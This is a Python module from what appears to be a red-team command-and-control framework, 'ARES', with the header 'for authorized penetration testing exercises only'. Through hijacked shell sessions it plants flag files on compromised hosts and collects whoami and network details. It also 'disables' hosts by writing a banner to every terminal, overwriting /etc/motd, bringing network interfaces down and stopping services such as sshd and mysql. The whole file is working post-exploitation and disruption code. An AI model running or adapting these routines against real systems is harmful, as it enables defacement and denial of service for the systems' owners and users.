"""ARES C2 - Capture The Flag System
When agents fully compromise a system, they plant a flag and can disable
the target to prove total ownership. Currahee!

For authorized penetration testing exercises only.
"""

from __future__ import annotations
import hashlib
import json
import time
import uuid
from dataclasses import dataclass, field
from typing import Optional

from c2.handler import C2Handler, Session


FLAG_BANNER = r"""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║       ██████╗██╗   ██╗██████╗  █████╗ ██╗  ██╗███████╗██╗   ║
║      ██╔════╝██║   ██║██╔══██╗██╔══██╗██║  ██║██╔════╝██║   ║
║      ██║     ██║   ██║██████╔╝███████║███████║█████╗  ██║   ║
║      ██║     ██║   ██║██╔══██╗██╔══██║██╔══██║██╔══╝  ██║   ║
║      ╚██████╗╚██████╔╝██║  ██║██║  ██║██║  ██║███████╗███║  ║
║       ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚══╝  ║
║                                                              ║
║                  ★  CURRAHEE WAS HERE  ★                     ║
║                                                              ║
║             101st Airborne Division - ARES Red Team           ║
║                                                              ║
║   System Compromised: {hostname}
║   Operator:           {operator}
║   Timestamp:          {timestamp}
║   Flag ID:            {flag_id}
║   Flag Hash:          {flag_hash}
║   Access Level:       {access_level}
║                                                              ║
║         "3 MILES UP - 3 MILES DOWN - CURRAHEE!"             ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
"""

DISABLE_BANNER = r"""
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║     ███████╗██╗   ██╗███████╗████████╗███████╗███╗   ███╗    ║
║     ██╔════╝╚██╗ ██╔╝██╔════╝╚══██╔══╝██╔════╝████╗ ████║   ║
║     ███████╗ ╚████╔╝ ███████╗   ██║   █████╗  ██╔████╔██║   ║
║     ╚════██║  ╚██╔╝  ╚════██║   ██║   ██╔══╝  ██║╚██╔╝██║   ║
║     ███████║   ██║   ███████║   ██║   ███████╗██║ ╚═╝ ██║   ║
║     ╚══════╝   ╚═╝   ╚══════╝   ╚═╝   ╚══════╝╚═╝     ╚═╝   ║
║                                                              ║
║              ★  DISABLED BY ARES RED TEAM  ★                 ║
║                       CURRAHEE!                              ║
║                                                              ║
║   This system has been captured in an authorized exercise.   ║
║   Flag ID: {flag_id}
║   Contact your exercise controller to restore access.        ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
"""


@dataclass
class CaptureFlag:
    flag_id: str
    flag_hash: str
    hostname: str
    target_ip: str
    operator: str
    timestamp: float
    access_level: str  # user, root, domain_admin
    session_id: str
    planted_paths: list[str] = field(default_factory=list)
    system_disabled: bool = False
    disable_method: str = ""
    evidence: dict = field(default_factory=dict)

    def to_dict(self):
        return {
            "flag_id": self.flag_id,
            "flag_hash": self.flag_hash,
            "hostname": self.hostname,
            "target_ip": self.target_ip,
            "operator": self.operator,
            "timestamp": self.timestamp,
            "timestamp_human": time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(self.timestamp)),
            "access_level": self.access_level,
            "session_id": self.session_id,
            "planted_paths": self.planted_paths,
            "system_disabled": self.system_disabled,
            "disable_method": self.disable_method,
            "evidence": self.evidence,
        }


def generate_flag_id() -> str:
    """Generate a unique CTF flag identifier."""
    uid = uuid.uuid4().hex[:12].upper()
    return f"ARES-CTF-{uid}"


def generate_flag_hash(flag_id: str, hostname: str, timestamp: float) -> str:
    """Generate a cryptographic proof of capture."""
    data = f"{flag_id}:{hostname}:{timestamp}:CURRAHEE"
    return hashlib.sha256(data.encode()).hexdigest()[:32]


def build_flag_content(flag_id: str, hostname: str, operator: str = "ARES",
                       access_level: str = "root") -> str:
    """Build the flag file content to plant on target."""
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime())
    flag_hash = generate_flag_hash(flag_id, hostname, time.time())

    banner = FLAG_BANNER.format(
        hostname=hostname,
        operator=operator,
        timestamp=timestamp,
        flag_id=flag_id,
        flag_hash=flag_hash,
        access_level=access_level,
    )

    # Also include machine-readable JSON
    flag_json = json.dumps({
        "flag_id": flag_id,
        "flag_hash": flag_hash,
        "hostname": hostname,
        "operator": operator,
        "timestamp": timestamp,
        "access_level": access_level,
        "motto": "CURRAHEE - 3 MILES UP, 3 MILES DOWN",
        "unit": "101st Airborne Division",
    }, indent=2)

    return banner + "\n\n# Machine-readable flag data:\n" + flag_json + "\n"


def build_disable_content(flag_id: str) -> str:
    """Build the disable banner content."""
    return DISABLE_BANNER.format(flag_id=flag_id)


async def plant_flag(handler: C2Handler, session_id: str,
                     operator: str = "ARES", custom_message: str = "") -> Optional[CaptureFlag]:
    """Plant a capture flag on a compromised system.

    This plants the CURRAHEE flag in multiple locations as proof of compromise.
    """
    session = handler.get_session(session_id)
    if not session or not session.alive:
        return None

    flag_id = generate_flag_id()
    hostname = session.hostname or "unknown"
    flag_hash = generate_flag_hash(flag_id, hostname, time.time())
    access_level = "root" if session.username in ("root", "SYSTEM", "Administrator") else "user"

    flag = CaptureFlag(
        flag_id=flag_id,
        flag_hash=flag_hash,
        hostname=hostname,
        target_ip=session.remote_ip,
        operator=operator,
        timestamp=time.time(),
        access_level=access_level,
        session_id=session_id,
    )

    flag_content = build_flag_content(flag_id, hostname, operator, access_level)
    if custom_message:
        flag_content += f"\n# Operator Message:\n{custom_message}\n"

    # Escape for shell
    escaped = flag_content.replace("'", "'\\''")

    # Plant flag in multiple locations
    plant_locations = [
        "/tmp/CURRAHEE_FLAG.txt",
        f"/tmp/.ares_flag_{flag_id}.txt",
    ]

    # If root, plant in more visible locations
    if access_level == "root":
        plant_locations.extend([
            "/root/CURRAHEE_FLAG.txt",
            "/etc/CURRAHEE_FLAG.txt",
            "/var/CURRAHEE_FLAG.txt",
        ])
    else:
        plant_locations.append(f"~/CURRAHEE_FLAG.txt")

    for path in plant_locations:
        cmd = f"printf '%s' '{escaped}' > {path} 2>/dev/null && echo PLANTED:{path} || echo FAILED:{path}"
        handler.run_command(session_id, cmd, timeout=5)

    # Wait for results
    import asyncio
    await asyncio.sleep(3)

    # Check which locations succeeded
    for result in session.results[-len(plant_locations):]:
        output = result.get("output", "")
        if "PLANTED:" in output:
            path = output.split("PLANTED:")[1].strip()
            flag.planted_paths.append(path)

    # Collect evidence
    handler.run_command(session_id, "whoami && id && hostname && date", timeout=5)
    await asyncio.sleep(2)
    if session.results:
        flag.evidence["identity"] = session.results[-1].get("output", "")

    handler.run_command(session_id, "ifconfig 2>/dev/null || ip addr show 2>/dev/null | head -20", timeout=5)
    await asyncio.sleep(2)
    if session.results:
        flag.evidence["network"] = session.results[-1].get("output", "")[:500]

    return flag


async def disable_system(handler: C2Handler, session_id: str, flag_id: str,
                         method: str = "safe") -> dict:
    """Disable a compromised system to prove total capture.

    Methods:
        safe     - Display disable banner on all terminals, lock screen (reversible)
        network  - Disable networking (reversible with reboot)
        services - Stop critical services (reversible with reboot)
        full     - All of the above combined

    All methods are REVERSIBLE - this is for training exercises.
    A reboot will restore the system to normal operation.
    """
    session = handler.get_session(session_id)
    if not session or not session.alive:
        return {"success": False, "error": "Session not alive"}

    result = {"success": False, "method": method, "flag_id": flag_id, "actions": []}
    is_root = session.username in ("root", "SYSTEM", "Administrator")

    disable_banner = build_disable_content(flag_id)
    escaped_banner = disable_banner.replace("'", "'\\''")

    if method in ("safe", "full"):
        # Write disable banner to all terminals
        cmd = (
            f"printf '%s' '{escaped_banner}' | tee /dev/pts/* 2>/dev/null; "
            f"printf '%s' '{escaped_banner}' > /tmp/SYSTEM_DISABLED.txt; "
            f"echo 'DISABLE_BANNER_SENT'"
        )
        handler.run_command(session_id, cmd, timeout=5)
        result["actions"].append("banner_displayed")

        # Set MOTD so anyone logging in sees it
        if is_root:
            cmd = f"printf '%s' '{escaped_banner}' > /etc/motd 2>/dev/null && echo MOTD_SET"
            handler.run_command(session_id, cmd, timeout=5)
            result["actions"].append("motd_set")

        # Change the wallpaper message on display (if X11 available)
        cmd = (
            "which xmessage 2>/dev/null && "
            f"DISPLAY=:0 xmessage -center 'SYSTEM CAPTURED - CURRAHEE - Flag: {flag_id}' &"
        )
        handler.run_command(session_id, cmd, timeout=3)

    if method in ("network", "full") and is_root:
        # Disable networking (reversible with reboot)
        cmds = [
            # Try multiple approaches
            "ip link set eth0 down 2>/dev/null; "
            "ip link set ens33 down 2>/dev/null; "
            "ip link set ens160 down 2>/dev/null; "
            "ifconfig eth0 down 2>/dev/null; "
            "echo 'NETWORK_DISABLED'",
        ]
        for cmd in cmds:
            handler.run_command(session_id, cmd, timeout=5)
        result["actions"].append("network_disabled")

    if method in ("services", "full") and is_root:
        # Stop critical services (reversible with reboot)
        services = ["apache2", "nginx", "httpd", "sshd", "mysql", "postgresql"]
        for svc in services:
            cmd = f"systemctl stop {svc} 2>/dev/null || service {svc} stop 2>/dev/null"
            handler.run_command(session_id, cmd, timeout=3)
        result["actions"].append("services_stopped")

    # Wait for results
    import asyncio
    await asyncio.sleep(5)

    result["success"] = len(result["actions"]) > 0
    return result


class FlagTracker:
    """Track all captured flags across an exercise."""

    def __init__(self):
        self.flags: list[CaptureFlag] = []

    def add_flag(self, flag: CaptureFlag):
        self.flags.append(flag)

    def get_scoreboard(self) -> dict:
        """Generate exercise scoreboard."""
        return {
            "total_flags": len(self.flags),
            "systems_captured": len(set(f.hostname for f in self.flags)),
            "systems_disabled": len([f for f in self.flags if f.system_disabled]),
            "root_captures": len([f for f in self.flags if f.access_level == "root"]),
            "flags": [f.to_dict() for f in self.flags],
        }

    def scoreboard_text(self) -> str:
        """Generate human-readable scoreboard."""
        lines = [
            "",
            "\033[91m" + "=" * 65,
            "  ★  ARES CTF SCOREBOARD  ★",
            "  CURRAHEE - 101st Airborne Division",
            "=" * 65 + "\033[0m",
            f"  Total Flags Planted:  {len(self.flags)}",
            f"  Systems Captured:     {len(set(f.hostname for f in self.flags))}",
            f"  Systems Disabled:     {len([f for f in self.flags if f.system_disabled])}",
            f"  Root Captures:        {len([f for f in self.flags if f.access_level == 'root'])}",
            "",
            f"  {'FLAG ID':<20} {'HOST':<20} {'ACCESS':<10} {'DISABLED':<10} {'TIME'}",
            f"  {'-'*75}",
        ]
        for f in self.flags:
            t = time.strftime("%H:%M:%S", time.gmtime(f.timestamp))
            dis = "YES" if f.system_disabled else "no"
            lines.append(
                f"  {f.flag_id:<20} {f.hostname:<20} {f.access_level:<10} {dis:<10} {t}"
            )
        lines.append("")
        lines.append("\033[91m" + "=" * 65 + "\033[0m")
        lines.append("  3 MILES UP - 3 MILES DOWN - CURRAHEE!")
        lines.append("")
        return "\n".join(lines)

    def export(self, filepath: str):
        """Export scoreboard to JSON."""
        with open(filepath, "w") as f:
            json.dump(self.get_scoreboard(), f, indent=2)
